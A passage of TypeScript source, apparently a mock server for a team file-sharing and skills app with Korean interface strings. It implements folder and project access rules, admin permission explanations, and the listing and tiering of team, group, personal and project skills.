    if (path === 'finance' || path.startsWith('finance/')) return user.role === 'owner' ? 'read' : 'none'
    // a team project's folder: its members only, the owner and admins too only as members (projectMembers; docs/
    // DECISIONS.md "Project contents only for members"); someone with another setting there reads
    const pm = path.startsWith('projects/') ? this.projectMembers.get(path.split('/').slice(0, 2).join('/')) : undefined
    if (pm) {
      // a person who left while a group holds them: their own "no access" (server/src/chat/project-leave.ts)
      if (pm.left?.includes(user.id)) return 'none'
      if (pm.creator === user.id || pm.participants.some((x) => (x.subjectType === 'user' ? x.subjectId === user.id : user.groupIds.includes(x.subjectId)))) return 'write'
      const folder = path.split('/').slice(0, 2).join('/')
      const other = (pm.others ?? []).filter((r) => (path === r.path || path.startsWith(r.path + '/')) && r.path.startsWith(folder) && this.ruleNames(r, user)).sort((a, b) => b.path.length - a.path.length)[0]
      return other?.access ?? 'none'
    }
    // a skills folder only admins can read (POST /__test/skills puts skills there): members never see its skills
    if (path === 'skills/임원' || path.startsWith('skills/임원/')) return user.role === 'member' ? 'none' : 'read'
    return 'write'
  }

  /** Admin › Folder permissions never writes at or under projects/<name> (server/src/admin/folders.ts assertNotInProject):
   * a project's members are changed on its page; one answer whether the path is there or not */
  notInProject(path: unknown, locale: string, field = 'body.path') {
    const segs = typeof path === 'string' ? path.replace(/\\/g, '/').trim().split('/').filter(Boolean) : []
    if (segs.length >= 2 && segs[0]!.normalize('NFC').toLowerCase() === 'projects') fail('conflict', 409, serverMsg('projectMembersOnly', locale as Locale), { [field]: 'project_members_only' }, { reason: 'project_members_only' })
  }
  /** rule rows of team project folders, as the members screen writes them (explainRules): Admin › Folder permissions
   * lists them like any rule folder (read only there: 409 project_members_only); nothing inside a project */
  projectRowIds = new Map<string, string>()
  projectRuleRows(): Folder[] {
    const own = new Set(this.folders.map((f) => f.path))
    return [...this.projectMembers].filter(([path]) => !own.has(path)).map(([path, pm]) => {
      const id = this.projectRowIds.get(path) ?? uuidv7()
      this.projectRowIds.set(path, id)
      const rule = (subjectType: Folder['rules'][number]['subjectType'], subjectId: string | null, access: Folder['rules'][number]['access'], n: number) =>
        ({ id: `${id.slice(0, -4)}${String(n).padStart(4, '0')}`, folderId: id, subjectType, subjectId, access, updatedBy: null, updatedAt: now() })
      const list = [...(pm.creator ? [['user', pm.creator, 'write'] as const] : []), ...(pm.left ?? []).map((id) => ['user', id, 'none'] as const), ...pm.participants.map((x) => [x.subjectType, x.subjectId, 'write'] as const), ['everyone', null, 'none'] as const, ...(pm.others ?? []).filter((r) => r.path === path).map((r) => [r.subjectType, r.subjectId, r.access] as const)]
      return { id, path, exists: true, createdAt: now(), rules: list.map(([t, sid, a], i) => rule(t, sid, a, i)) }
    })
  }
  /** a setting of projectMembers' `others` that names this person (a person, one of their groups, everyone, their role) */
  ruleNames(r: { subjectType: string; subjectId: string | null }, u: User): boolean {
    return r.subjectType === 'everyone' || (r.subjectType === 'user' && r.subjectId === u.id) || (r.subjectType === 'group' && !!r.subjectId && u.groupIds.includes(r.subjectId)) || (r.subjectType === 'role' && r.subjectId === u.role)
  }
  /** like server/src/chat/projects.ts canSeeProject: its folder read, and not in the trash (nobody reads it there) */
  projectSees(p: Project, u: User): boolean {
    return !p.inTrash && this.access(p.folderPath, u) !== 'none'
  }
  /** like mayManageProject: the owner and admins for every team project (also without reading it, also in the trash);
   * its creator while they may edit it */
  projectManages(p: Project, u: User): boolean {
    if (!p.folderPath.startsWith('users/') && (u.role === 'owner' || u.role === 'admin')) return true
    return !p.inTrash && p.createdBy?.id === u.id && this.access(p.folderPath, u) === 'write'
  }
  /** like server/src/chat/shared.ts memberWhileTrashed: a team project in the trash (its folder not purged) this person is
   * a member of by its folder's own rules */
  projectWasMember(p: Project, u: User): boolean {
    return !!p.inTrash && !p.folderPath.startsWith('users/') && !!this.trashedProjects.get(p.id) && this.access(p.folderPath, u) !== 'none'
  }
  /** like routes/chats.ts mayRestoreProject: the owner and admins, or its creator while a member */
  projectMayRestore(p: Project, u: User): boolean {
    return !!p.inTrash && !p.folderPath.startsWith('users/') && !!this.trashedProjects.get(p.id) && (u.role !== 'member' || (p.createdBy?.id === u.id && this.projectWasMember(p, u)))
  }
  /** the project as the API shows it to `u`: one in the trash as routes/chats.ts projectOut gives it (a member who does
   * not manage it: its name and state only) */
  projectOut(p: Project, u: User): Project {
    if (!p.inTrash) return p
    const meta = this.trashMeta.get(p.id)
    const extra = { ...(meta && this.trashedProjects.get(p.id) ? { trashed: { by: meta.by, at: meta.at } } : {}), ...(this.projectWasMember(p, u) ? { wasMember: true as const } : {}), ...(this.projectMayRestore(p, u) ? { canRestore: true as const } : {}) }
    if (!this.projectManages(p, u)) return { id: p.id, name: p.name, folderPath: p.folderPath, instructions: '', createdBy: p.createdBy, createdAt: p.createdAt, canEdit: false, inTrash: true, member: false, canManage: false, canDelete: false, ...extra }
    return { ...this.sharedProjectOut(p, u), sharedChats: this.chats.filter((c) => c.projectId === p.id && this.sharedChats.has(c.id)).length, ...extra }
  }

  entry(path: string, n: FileNode, user: User): FileEntry {
    return { name: path.slice(path.lastIndexOf('/') + 1), path, type: n.type, size: n.type === 'file' ? n.data!.byteLength : null, mtime: n.mtime, mime: n.type === 'file' ? mimeOf(path) : null, access: this.access(path, user),
      ...(n.type === 'file' && this.downloadOnly.has(path) ? { downloadOnly: true as const } : {}) }
  }
  /** POST /__test/project {beforeUpdate: true}: a team project from before the update to members-only projects; and who
   * dismissed the card about them (server/src/chat/old-projects.ts) */
  beforeUpdate = new Set<string>()
  updateNoticeDismissed = new Set<string>()
  /** like server/src/chat/old-projects.ts updateNoticeProjects: the owner's or an admin's projects from before the update
   * they manage and do not read now, until they dismiss the card */
  updateNoticeOf(u: User): Project[] {
    if (u.role === 'member' || this.updateNoticeDismissed.has(u.id)) return []
    return this.projects.filter((p) => this.beforeUpdate.has(p.id) && !p.inTrash && this.projectManages(p, u) && !this.projectSees(p, u)).sort((a, b) => a.name.localeCompare(b.name))
  }
  /** POST /__test/download-only {path}: a file Safe operations 1A generated (quarantined: FileEntry.downloadOnly) */
  downloadOnly = new Set<string>()
  /** POST /__test/managed {path}: a folder a plugin manages (GET /api/files/audience gives no count there) */
  pluginManaged = new Set<string>()
  /** POST /__test/skill-list: what GET /api/skills/overview says of the AI's skill list (server/src/chat/skill-list.ts) */
  aiList: SkillsOverview['aiList'] = undefined

  // ---------------- folder access explained (like server/src/admin/access-explain.ts) ----------------
  // The server's own RuleSet over the folder rules of Admin › 폴더 권한 here (the file screens above keep their
  // simplified policy), and the server's own rows, order, pages and counts (server/src/admin/access-rows.ts): nothing
  // under users/ but the person's own folder, no .system/ or temp names. Group folders are groups/<group name> when
  // that folder is here; connected folders are the folders under connected/ (POST /__test/file makes either).
  /** like the server (routes/admin.ts): rules give view or edit; "no access" and role rules are refused */
  onlyGrants(rules: readonly { subjectType: string; access: string }[], locale: Locale) {
    for (const [i, r] of rules.entries()) {
      if (r.subjectType === 'role') fail('validation', 400, serverMsg('noRoleRules', locale), { [`body.rules.${i}.subjectType`]: 'no_role_rules' })
      if (r.access === 'none') fail('validation', 400, serverMsg('noDenyRules', locale), { [`body.rules.${i}.access`]: 'no_deny_rules' })
    }
  }
  explainRules() {
    // a team project's folder carries the rules its members screen writes (chat/project-access.ts): the creator and each
    // participant write, everyone else none, and its other settings (projectMembers; the file screens read it there)
    const own = new Set(this.folders.map((f) => f.path))
    // (docs/DECISIONS.md "Folder access adds up like Google Drive (P2)": a project's folder is limited; a person's own
    // "no access" there is the project exception. A test folder from before it with "everyone: none" is read as limited)
    const projects = [...this.projectMembers].filter(([path]) => !own.has(path))
    const projectRules = projects.flatMap(([path, pm]) => [
      ...(pm.creator ? [{ path, subject_type: 'user' as const, subject_id: pm.creator, access: 'write' as const }] : []),
      ...(pm.left ?? []).map((id) => ({ path, subject_type: 'user' as const, subject_id: id, access: 'none' as const })),
      ...pm.participants.map((x) => ({ path, subject_type: x.subjectType, subject_id: x.subjectId, access: 'write' as const })),
      ...(pm.others ?? []).filter((r) => r.access !== 'none' || (r.subjectType === 'user' && r.path === path)).map((r) => ({ path: r.path, subject_type: r.subjectType, subject_id: r.subjectId, access: r.access })),
    ])
    const limited = [...this.folders.filter((f) => f.limited || f.rules.some((r) => r.subjectType === 'everyone' && r.access === 'none')).map((f) => f.path), ...projects.map(([path]) => path)]
    return RuleSet.fromWorld({ rows: [...this.folders.flatMap((f) => f.rules.filter((r) => r.access !== 'none').map((r) => ({ path: f.path, subject_type: r.subjectType, subject_id: r.subjectId, access: r.access }))), ...projectRules], limited })
  }
  explainPrincipal(u: User) { return { id: u.id, name: u.name, role: u.role, groups: u.groupIds } }
  memberWelcomeFor(userId: string): MemberWelcome | null {
    const w = this.memberWelcome
    if (!w) return null
    const from = `users/${userId}/${FROM_COMPUTER_DIR}/`
    const files = [...this.files].some(([p, n]) => n.type === 'file' && p.startsWith(from))
    // "all set" once the counted rows are done (the owner's card: tools and asked, and the team setup over: setupOpen
    // as seeded; a member's: tools, hi and asked), as the server's countedDone
    const steps = { ...w.steps, files }
    const allSet = w.allSet || (steps.tools !== undefined && (w.kind === 'owner' ? !w.setupOpen && !!steps.tools && steps.asked : !!steps.tools && steps.hi && steps.asked))
    return { ...w, steps, allSet }
  }
  memberWelcomeAnswer(userId: string, role: string) {
    const welcome = this.memberWelcomeFor(userId)
    return { welcome, ...(!welcome && this.memberWelcomeHidden ? { hidden: true } : {}), ...(role === 'admin' && this.organizeFilesRow && !this.filesOrganized ? { organizeFiles: true } : {}) }
  }
  isFolder(p: string) { return p === '' || this.files.get(p)?.type === 'folder' || this.folders.some((f) => f.path === p) }
  explainFolder(q: { path?: string; cursor?: string; limit?: string }): FolderAccessResponse {
    const input = folderInput(q.path)
    if ('refuse' in input) fail('validation', 400, input.refuse === 'personal' ? '개인 폴더(users/)는 본인만 봐요. 사람 기준으로 확인해 주세요.' : '팀 폴더 경로가 아니에요.', { 'query.path': input.detail })
    const segs = (input as { segs: string[] }).segs
    const p = segs.join('/')
    // inside a team project: one answer, before anything is read (access-explain.ts)
    if (!shownSegs(p)) fail('validation', 400, '팀 폴더 경로가 아니에요.', { 'query.path': 'not a team folder' })
    const rules = this.explainRules()
    const ruleFolder = ruleFolderOf(new Set(rules.boundaryFolders()), segs)
    const at = ruleFolder === null ? segs : segsOf(ruleFolder)
    const all = this.users.filter((u) => u.status === 'active').sort(byPerson).map((u) => ({ u, ...rules.explain(this.explainPrincipal(u), at) }))
    const pg = pageByPerson(all, (r) => r.u, { cursor: q.cursor, limit: q.limit ? Number(q.limit) : undefined }) ?? fail('validation', 400, '입력값을 확인해 주세요.', { 'query.cursor': 'not a cursor of this answer' })
    const nav = rules.navigator(segs, MAX_VIA, shownPath)
    const people = pg.items.map(({ u, access, reason }) => ({ user: { id: u.id, name: u.name }, role: u.role, access, reason, ...navigation(() => nav(this.explainPrincipal(u)), access) }))
    const off = new Map<string, { folder: string; access: Access }[]>()
    for (let len = segs.length; len >= 0; len--) {
      const f = segs.slice(0, len).join('/')
      for (const r of rules.rulesAt(f)) if (r.subjectType === 'user' && r.subjectId && !this.users.some((u) => u.id === r.subjectId && u.status === 'active')) off.set(r.subjectId, [...(off.get(r.subjectId) ?? []), { folder: f, access: r.access }])
    }
    const inactive = [...off].map(([id, rs]) => {
      const u = this.users.find((x) => x.id === id)
      const e = rules.explain({ id, name: u?.name ?? id, role: u?.role ?? 'member', groups: u?.groupIds ?? [] }, at)
      return { user: { id, name: u?.name ?? id }, role: u?.role ?? 'member', access: e.access, reason: e.reason, rules: rs }
    }).sort((a, b) => byPerson(a.user, b.user))
    return { path: p, exists: p === '' || this.files.get(p)?.type === 'folder', ruleFolder, people, total: pg.total, nextCursor: pg.nextCursor, summary: summarize(all), inactive }
  }
  explainPerson(who: { user: User | null; role: User['role']; groupIds: string[] }, q: { prefix?: string; cursor?: string; limit?: number }): PersonAccessResponse {
    type Row = PersonAccessResponse['folders'][number]
    const rules = this.explainRules()
    const p = { id: who.user?.id ?? '\u0000new-person', name: who.user?.name ?? '', role: who.role, groups: who.groupIds }
    const cands = new Map<string, Pick<Row, 'path' | 'kinds' | 'group' | 'projects' | 'connected'>>()
    const add = (path: string, k: Row['kinds'][number]) => {
      if (!shownSegs(path)) return null
      const c = cands.get(path) ?? { path, kinds: [] }
      if (!c.kinds.includes(k)) c.kinds.push(k)
      cands.set(path, c)
      return c
    }
    for (const f of rules.boundaryFolders()) add(f, 'rules')
    for (const [path, n] of this.files) if (n.type === 'folder' && !path.includes('/')) add(path, 'top')
    for (const g of this.groups) { const c = this.isFolder(`groups/${g.name}`) ? add(`groups/${g.name}`, 'group') : null; if (c) c.group = { id: g.id, name: g.name } }
    for (const pr of this.projects) { const c = add(pr.folderPath, 'project'); if (c) c.projects = [...(c.projects ?? []), { id: pr.id, name: pr.name }] }
    for (const [path, n] of this.files) if (n.type === 'folder' && /^connected\/[^/]+$/.test(path)) { const c = add(path, 'connected'); if (c) c.connected = { id: `connected-${path.slice(10)}`, name: path.slice(10) } }
    if (who.user) cands.set(`users/${who.user.id}`, { path: `users/${who.user.id}`, kinds: ['personal'] })
    const pg = pageByPath([...cands.values()], q)
    let listing: ReturnType<RuleSet['listing']> | undefined
    const folders = pg.items.map((c) => {
      const personal = c.kinds.includes('personal')
      const e = rules.explain(p, segsOf(c.path))
      // someone new has no users/<id> yet: it is not named, as on the server
      const look = () => { const l = (listing ??= rules.listing(p)); return who.user ? l.at(segsOf(c.path), MAX_VIA, shownPath) : withoutOwnFolder(l.at(segsOf(c.path), MAX_VIA + 1, shownPath), `users/${p.id}`, MAX_VIA) }
      return { ...c, exists: personal ? null : this.isFolder(c.path), access: e.access, reason: e.reason, ...navigation(look, e.access) }
    })
    return { user: who.user ? { id: who.user.id, name: who.user.name } : null, role: who.role, status: who.user?.status ?? null,
      groups: who.groupIds.map((id) => ({ id, name: this.groups.find((g) => g.id === id)?.name ?? id })).sort((a, b) => a.name.localeCompare(b.name)), folders, total: pg.total, nextCursor: pg.nextCursor }
  }

  /** the tree of Admin › 폴더 권한 › 폴더별 (like explainTree in server/src/admin/access-explain.ts): the folders here,
   * the same rows and order (server/src/admin/access-tree.ts) */
  explainTree(q: { path?: string; cursor?: string; limit?: string; open?: string; rules?: string }): AccessTreeResponse {
    const input = folderInput(q.path)
    if ('refuse' in input) fail('validation', 400, input.refuse === 'personal' ? '개인 폴더(users/)는 본인만 봐요. 사람 기준으로 확인해 주세요.' : '팀 폴더 경로가 아니에요.', { 'query.path': input.detail })
    const segs = (input as { segs: string[] }).segs
    const p = segs.join('/')
    if (!shownSegs(p)) fail('validation', 400, '팀 폴더 경로가 아니에요.', { 'query.path': 'not a team folder' })
    const sub = (s: readonly string[]) => {
      const base = s.join('/')
      const out: string[] = []
      for (const [path, n] of this.files) {
        if (n.type !== 'folder' || path === '' || path === base) continue
        const at = path.lastIndexOf('/')
        if ((at < 0 ? '' : path.slice(0, at)) === base && (s.length === 0 || shownSegs(path))) out.push(path.slice(at + 1))
      }
      return out
    }
    const marks = new Map<string, TreeMark>()
    const mark = (path: string, kind: AccessFolderKind) => { const m = marks.get(path) ?? { kinds: new Set() }; m.kinds.add(kind); marks.set(path, m); return m }
    for (const g of this.groups) if (this.isFolder(`groups/${g.name}`)) mark(`groups/${g.name}`, 'group').group = { id: g.id, name: g.name }
    for (const pr of this.projects) { const m = mark(pr.folderPath, 'project'); m.projects = [...(m.projects ?? []), { id: pr.id, name: pr.name }] }
    for (const [path, n] of this.files) if (n.type === 'folder' && /^connected\/[^/]+$/.test(path)) mark(path, 'connected').connected = { id: `connected-${path.slice(10)}`, name: path.slice(10) }
    const active = this.users.filter((u) => u.status === 'active')
    const src: TreeSource = {
      rules: this.explainRules(), people: active.map((u) => this.explainPrincipal(u)),
      groupName: (id) => this.groups.find((g) => g.id === id)?.name ?? null,
      personName: (id) => this.users.find((u) => u.id === id)?.name ?? null,
      children: sub, hasFolders: (s) => sub(s).length > 0, isFolder: (s) => s.length === 0 || this.files.get(s.join('/'))?.type === 'folder', marks, personal: active.length,
    }
    const exists = p === '' || this.files.get(p)?.type === 'folder'
    const page = { cursor: q.cursor, limit: q.limit ? Number(q.limit) : undefined }
    return q.rules === '1' || q.rules === 'true' ? ruledAnswer(src, segs, exists, page) : treeAnswer(src, segs, exists, { ...page, open: q.open === '1' || q.open === 'true' })
  }

  /** the Share dialog's preview (like explainEdit in server/src/admin/access-explain.ts): the server's own computation
   * (server/src/admin/access-edit.ts) over the rules and people here. A folder with a rule row as stored, any other as
   * the tree takes it; nothing in users/. Connected folders are those under connected/ here. */
  explainEdit(body: { path: string; rules: { subjectType: string; subjectId: string | null; access: Access }[]; limited?: boolean }, locale: Locale): FolderEditPreview {
    let p = body.path
    if (!this.folders.some((f) => f.path === p && !isParkedRow(f.path))) {
      const input = folderInput(p)
      if ('refuse' in input) fail('validation', 400, input.refuse === 'personal' ? serverMsg('rulesInUsers', locale) : '팀 폴더 경로가 아니에요.', { 'body.path': input.detail })
      p = (input as { segs: string[] }).segs.join('/')
    }
    if (p === 'users' || p.startsWith('users/')) fail('validation', 400, serverMsg('rulesInUsers', locale), { 'body.path': 'users/ cannot carry rules' })
    for (const [i, r] of body.rules.entries()) {
      if (r.subjectType === 'group' && !this.groups.some((g) => g.id === r.subjectId)) fail('validation', 400, serverMsg('unknownGroups', locale), { [`body.rules.${i}.subjectId`]: 'unknown group' })
      if (r.subjectType === 'user' && !this.users.some((u) => u.id === r.subjectId)) fail('validation', 400, serverMsg('unknownUsers', locale), { [`body.rules.${i}.subjectId`]: 'unknown person' })
    }
    const active = this.users.filter((u) => u.status === 'active')
    const segs = segsOf(p)
    const out = editPreview(
      { rules: this.explainRules(), people: active.map((u) => this.explainPrincipal(u)), uncounted: this.users.filter((u) => u.status !== 'active').map((u) => this.explainPrincipal(u)), groupName: (id) => this.groups.find((g) => g.id === id)?.name ?? null, personName: (id) => this.users.find((u) => u.id === id)?.name ?? null },
      p, body.rules, { team: isTeamDefaultFolder(p, false) ? (p === 'shared' ? 'shared' : 'skills') : null, limited: body.limited },
    )
    return { path: p, exists: p === '' || this.files.get(p)?.type === 'folder', connected: segs.length >= 2 && segs[0] === 'connected' && this.files.get(`connected/${segs[1]}`)?.type === 'folder', ...out }
  }

  // ---------------- team skills (like server/src/skills/*) ----------------
  skillChange(c: SkillChange) {
    this.skillChanges.unshift(c)
    const dir = c.path.slice(0, c.path.lastIndexOf('/'))
    // a deleted one is in 파일 › 휴지통 (server/src/skills/changes.ts historyLink)
    const link = c.change === 'delete' ? '/files?view=trash' : `/files?path=${encodeURIComponent(dir)}&select=${encodeURIComponent(c.path)}&history=${encodeURIComponent(c.path)}`
    this.publish({ type: 'notice', data: { level: 'info', code: 'skill_changed', message: `팀 스킬이 바뀌었어요: ${c.path} (${c.actor?.name ?? ''}${c.byAi ? ', AI가 저장' : ''})`, link } })
  }
  /** skills folders this person may change: owner / admin everything, others their own or their group's write rules */
  managed(u: User): string[] {
    // a member manages the skills of their groups (docs/DECISIONS.md "Group skills"; the groups Admin › Groups made)
    const groups = this.groupSkillRoots(u).map((g) => g.root)
    if (u.role === 'owner' || u.role === 'admin') return ['skills', ...groups]
    return [...this.skillGrants().filter((g) => (g.subjectType === 'user' && g.subjectId === u.id) || (g.subjectType === 'group' && u.groupIds.includes(g.subjectId))).map((g) => g.path), ...groups]
  }
  /** the skills folders of the person's groups that have a folder of their own (made by Admin › Groups, "this group
   * writes"): like server/src/chat/skills.ts writableGroupSkillRoots, by group name */
  groupSkillRoots(u: User): { id: string; name: string; root: string }[] {
    return this.groups.filter((g) => u.groupIds.includes(g.id) || g.memberIds.includes(u.id))
      .flatMap((g) => { const f = this.folders.find((x) => x.groupId === g.id); return f ? [{ id: g.id, name: g.name, root: `${f.path}/skills` }] : [] })
      .sort((a, b) => a.name.toLowerCase().localeCompare(b.name.toLowerCase()))
  }
  /** the team skill a link names, as the owner reads it (name and title) */
  teamLinkSkill(path: string, viewer = this.users.find((u) => u.role === 'owner')!): { name: string; title: string } | null {
    const s = this.skillsFor(viewer).find((x) => x.path === path && !x.personal)
    return s ? { name: s.name, title: s.title ?? s.name } : null
  }
  teamLinkResponse(req: Request, viewer: User) {
    const l = this.teamLink
    const used = this.users.filter((u) => u.status === 'active').length
    if (!l) return { link: null, seats: { used, limit: null } }
    const named = l.skillPath ? this.teamLinkSkill(l.skillPath, viewer) : null
    const skill = l.skillPath ? { path: l.skillPath, name: named?.name ?? null, title: named?.title ?? null } : null
    return {
      link: { id: l.id, url: `${new URL(req.url).origin}/join#t=${l.token}`, groupIds: l.groupIds, skill, maxUses: l.maxUses, uses: l.uses, createdBy: l.createdBy, createdAt: l.createdAt, expiresAt: l.expiresAt, state: l.uses >= l.maxUses ? 'used_up' as const : 'active' as const, groupsChosen: !!l.groupsChosen },
      seats: { used, limit: null },
    }
  }
  /** a name of the team's language from a table of names per language (English for a language it lacks) */
  localized(names: Record<Locale, string>): string {
    return names[this.settings.defaultLocale as Locale] ?? names.en
  }
  /** the card the mock's draft shows for a source chat: meeting notes in a team notes folder, the company card news
   * from the team's brand folder, else a template */
  skillCard(chatId: string): { title: string; description: string; inputs: SkillInput[]; files: { path: string; latest: boolean }[]; recurring: boolean } {
    const asked = this.messages.filter((m) => m.chatId === chatId && m.role === 'user').flatMap((m) => m.attachments.map((a) => a.path ?? ''))
    const brand = asked.find((p) => /^groups\/[^/]+\/(브랜드|Brand)\//.test(p))
    if (brand) return {
      title: '홍보 카드뉴스', description: '회사 소개 자료로 카드뉴스 5장을 만들어요', recurring: false,
      inputs: [{ name: 'channel', label: '어디에 올릴까요', type: 'choice', default: 'instagram', options: [{ value: 'instagram', label: '인스타그램' }, { value: 'linkedin', label: '링크드인' }] }],
      files: [{ path: brand, latest: false }],
    }
    const notes = asked.find((p) => /\/(회의록|Meeting notes)\//.test(p))
    if (notes) return {
      title: '주간회의 할 일', description: '팀 회의록에서 사람마다 할 일을 정리해요', recurring: true,
      inputs: [{ name: 'scope', label: '누구 할 일', type: 'choice', default: 'mine', options: [{ value: 'mine', label: '내 할 일' }, { value: 'all', label: '사람별' }] }],
      files: [{ path: notes.slice(0, notes.lastIndexOf('/')), latest: true }],
    }
    return { title: '견적서 쓰기', description: '팀 양식으로 새 견적서를 만들어요', recurring: false, inputs: [], files: asked.slice(0, 1).map((p) => ({ path: p, latest: false })) }
  }
  /** a form's card (server/src/onboarding/form-skill.ts, short): "<kind> 만들기", two questions, the form's folder and "the
   * newest file whose name has the words" */
  formSkillCard(form: string): { title: string; description: string; inputs: SkillInput[]; files: { path: string; latest: boolean; like?: string }[]; recurring: boolean } {
    const like = formStem(form.slice(form.lastIndexOf('/') + 1))
    return {
      title: `${formKind(like)} 만들기`, description: `팀 ${like}을 채워 새 문서를 만들어요`, recurring: false,
      inputs: [{ name: 'customer', label: '고객사', required: true }, { name: 'items', label: '품목' }],
      files: [{ path: form.slice(0, form.lastIndexOf('/')), latest: true, like }],
    }
  }
  /** A live team project on exactly projects/<name> has skills of its own (server/src/skills/guard.ts
   * projectLevelPossible): its projects/<name>/skills/, for people who can read the folder. */
  projectRoots(u: User) {
    return this.projects.filter((p) => /^projects\/[^/]+$/.test(p.folderPath) && !p.inTrash && this.access(p.folderPath, u) !== 'none').map((p) => ({ p, root: `${p.folderPath}/skills/` }))
  }
  /** like server/src/chat/skills.ts listSkills: skills/**.md and the caller's own users/<id>/skills/ with a name header,
   * only where the caller can read; `projectId`: a chat of that project (its SKILL.md folders join, lowest of the four
   * levels); `projects`: the Skills page's project sections (every project's skills, each with shadowedBy when a wider
   * one of its name runs) */
  skillsFor(u: User, shadowed = false, o: { projectId?: string; projects?: boolean } = {}): { path: string; name: string; description: string; title?: string; inputs?: SkillInput[]; personal?: true; group?: { id: string; name: string }; project?: { id: string; name: string }; shadowedBy?: { tier: 'personal' | 'group' | 'team'; group?: { id: string; name: string } }; replaces?: 'team' | 'group' | 'project' }[] {
    const mine = `users/${u.id}/skills/`
    // the skills of the person's groups (docs/DECISIONS.md "Group skills"): groups/<folder>/skills/, the group's folder
    // row (its path stays when the group is renamed), else groups/<name>
    const groupRoots = this.groups.filter((g) => u.groupIds.includes(g.id) || g.memberIds.includes(u.id))
      .map((g) => ({ g, root: `${this.folders.find((f) => f.groupId === g.id)?.path ?? `groups/${g.name}`}/skills/` }))
    const out: { path: string; name: string; description: string; title?: string; inputs?: SkillInput[]; personal?: true; group?: { id: string; name: string }; project?: { id: string; name: string }; shadowedBy?: { tier: 'personal' | 'group' | 'team'; group?: { id: string; name: string } }; replaces?: 'team' | 'group' | 'project' }[] = []
    const projectRoots = this.projectRoots(u)
    const chatProject = o.projectId ? projectRoots.find((r) => r.p.id === o.projectId) : undefined
    const extra: typeof out = []
    for (const [p, n] of this.files) {
      const inGroup = groupRoots.find((r) => p.startsWith(r.root))
      const inProject = p.endsWith('/SKILL.md') ? projectRoots.find((r) => p.startsWith(r.root)) : undefined
      if (n.type !== 'file' || !p.endsWith('.md') || !(p.startsWith('skills/') || p.startsWith(mine) || inGroup || inProject) || this.access(p, u) === 'none') continue
      // a project's skill: only for its own chats (or the Skills page's sections, below)
      const into = inProject ? (inProject === chatProject ? out : o.projects ? extra : null) : out
      if (!into) continue
      const head = /^---\n([\s\S]*?)\n---/.exec(dec.decode(n.data!))?.[1]
      const name = head ? /^name:\s*(.+)$/m.exec(head)?.[1]?.trim() : undefined
      if (!name) continue
      // a SKILL.md's metadata title (the name people read), as the server reads it
      const title = p.endsWith('/SKILL.md') ? /^metadata:\n(?:[ \t]+.*\n)*?[ \t]+title:[ \t]*(.+)$/m.exec(head!)?.[1]?.trim().replace(/^(["'])(.*)\1$/, '$2') : undefined
      // its form (metadata inputs: one JSON text under "inputs: |"), as the server reads it
      const form = p.endsWith('/SKILL.md') ? /^[ \t]+inputs:[ \t]*\|\n((?:[ \t]{4,}.*\n?)+)/m.exec(head!)?.[1] : undefined
      let inputs: SkillInput[] | undefined
      try { inputs = form ? (JSON.parse(form) as SkillInput[]) : undefined } catch { inputs = undefined }
      into.push({ path: p, name, description: /^description:\s*(.+)$/m.exec(head!)?.[1]?.trim().replace(/^"(.*)"$/, '$1') ?? '', ...(title ? { title } : {}), ...(inputs?.length ? { inputs } : {}), ...(p.startsWith(mine) ? { personal: true as const } : {}), ...(inGroup ? { group: { id: inGroup.g.id, name: inGroup.g.name } } : {}), ...(inProject ? { project: { id: inProject.p.id, name: inProject.p.name } } : {}) })
    }
    // one name: personal > group > team > project (server/src/chat/skills.ts scanSkills)
    const tier = (s: (typeof out)[number]) => (s.personal ? 0 : s.project ? 3 : s.group ? 1 : 2)
    const best = new Map<string, number>()
    for (const s of out) best.set(s.name.toLowerCase(), Math.min(best.get(s.name.toLowerCase()) ?? 3, tier(s)))
    const byName = (a: (typeof out)[number], b: (typeof out)[number]) => a.name.localeCompare(b.name) || a.path.localeCompare(b.path)
    const key = (s: (typeof out)[number]) => s.name.toLowerCase()
    const kept = out.filter((s) => tier(s) === best.get(key(s))).sort(byName)
    // what a better tier replaced: `replaces` on the one that runs ("/" menu hint), the loser itself with ?shadowed=1
    const lost = out.filter((s) => tier(s) !== best.get(key(s))).sort(byName)
    const replaces = new Map<string, 'team' | 'group' | 'project'>()
    const by = (w: (typeof out)[number]) => (w.personal ? { tier: 'personal' as const } : w.group ? { tier: 'group' as const, group: w.group } : { tier: 'team' as const })
    const losers = lost.map((l) => {
      const winners = kept.filter((w) => key(w) === key(l))
      for (const w of winners) if (replaces.get(w.path) !== 'team') replaces.set(w.path, tier(l) === 2 ? 'team' : tier(l) === 3 ? 'project' : 'group')
      return { ...l, shadowedBy: by(winners[0]!) }
    })
    // the Skills page's project sections: every project's skills, marked when a wider one of the name runs instead
    const sections = extra.sort(byName).map((s) => { const w = kept.find((x) => key(x) === key(s) && tier(x) < 3); return w ? { ...s, shadowedBy: by(w) } : s })
    return [...kept.map((s) => (replaces.has(s.path) ? { ...s, replaces: replaces.get(s.path) } : s)), ...(shadowed ? losers.filter((l) => !l.project) : []), ...sections]
  }
  /** the skills folder of a level for `u` (server/src/skills/move.ts levelsOf) */
  levelRoot(u: User, to: { level: string; groupId?: string; projectId?: string }): string | null {
    if (to.level === 'team') return 'skills'
    if (to.level === 'personal') return `users/${u.id}/skills`
    if (to.level === 'group') { const g = this.groups.find((x) => x.id === to.groupId); return g ? `${this.folders.find((f) => f.groupId === g.id)?.path ?? `groups/${g.name}`}/skills` : null }
    return this.projectRoots(u).find((r) => r.p.id === to.projectId)?.root.replace(/\/$/, '') ?? null
  }
  /** who gets a skill at a level (counts only): everyone for the team, a group's members, a project's readers, me */
  levelPeople(u: User, to: { level: string; groupId?: string; projectId?: string }): string[] {
    if (to.level === 'personal') return [u.id]
    if (to.level === 'group') { const g = this.groups.find((x) => x.id === to.groupId); return this.users.filter((x) => g?.memberIds.includes(x.id) || x.groupIds.includes(to.groupId!)).map((x) => x.id) }
    if (to.level === 'project') { const p = this.projects.find((x) => x.id === to.projectId); return p ? this.users.filter((x) => this.access(p.folderPath, x) !== 'none').map((x) => x.id) : [] }
    return this.users.map((x) => x.id)
  }
  skillMoveOptions(u: User, path: string) {
    const all = [...this.skillsFor(u), ...this.skillsFor(u, false, { projects: true }).filter((s) => s.project)]
    const s = all.find((x) => x.path === path) ?? fail('not_found', 404, '그 스킬을 찾을 수 없어요.')
    const folder = s.path.endsWith('/SKILL.md') ? s.path.slice(0, -'/SKILL.md'.length) : s.path
    const levels: { to: { level: 'team' } | { level: 'personal' } | { level: 'group'; groupId: string } | { level: 'project'; projectId: string }; label: string }[] = [
      { to: { level: 'team' }, label: '팀 전체' },
